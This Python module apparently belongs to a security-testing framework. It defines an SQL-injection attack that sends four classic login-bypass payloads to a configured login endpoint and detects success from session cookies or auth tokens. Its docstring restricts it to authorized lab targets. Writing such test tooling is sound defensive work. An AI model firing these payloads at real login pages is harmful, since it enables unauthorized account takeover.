"""Attack: SQL-injection authentication bypass against a login endpoint. Active,
so it runs only when the target carries a login config (path + field names);
without it there is nothing to attack and it returns no findings.

The success detector (`looks_authenticated`) is pure and tested with fixtures;
`run` sends the payloads. Point this only at an authorized, deliberately
vulnerable lab or your own app."""
from __future__ import annotations

from ..attack import Attack, Finding, register

# Classic login-bypass payloads: each tries to turn the WHERE clause always-true.
LOGIN_BYPASS_PAYLOADS = [
    "' OR 1=1--",
    "admin'--",
    "' OR '1'='1' --",
    "') OR ('1'='1",
]


def _deep_has_key(obj, key: str) -> bool:
    if isinstance(obj, dict):
        return key in obj or any(_deep_has_key(v, key) for v in obj.values())
    if isinstance(obj, list):
        return any(_deep_has_key(v, key) for v in obj)
    return False


def looks_authenticated(resp) -> bool:
    """Heuristic that a login succeeded: a 200 carrying a session cookie or an
    auth token in the JSON. Tuned for lab apps (e.g. Juice Shop returns an
    'authentication' object with a 'token'); a failed login returns 401."""
    if resp.status != 200:
        return False
    if "session" in resp.header("set-cookie").lower():
        return True
    data = resp.json
    return _deep_has_key(data, "token") or _deep_has_key(data, "authentication")


@register
class SqliAttack(Attack):
    name = "sqli"

    def run(self, target) -> list[Finding]:
        login = getattr(target, "login", None)
        if not login:
            return []  # no login configured; nothing to attack
        for payload in LOGIN_BYPASS_PAYLOADS:
            resp = target.post_json(login["path"], {
                login["user_field"]: payload,
                login["pass_field"]: payload,
            })
            if looks_authenticated(resp):
                return [Finding("sqli", "login", "critical", passed=False,
                                defense_id="sqli", detail=f"payload {payload!r} bypassed login")]
        return [Finding("sqli", "login", "critical", passed=True, defense_id="sqli")]
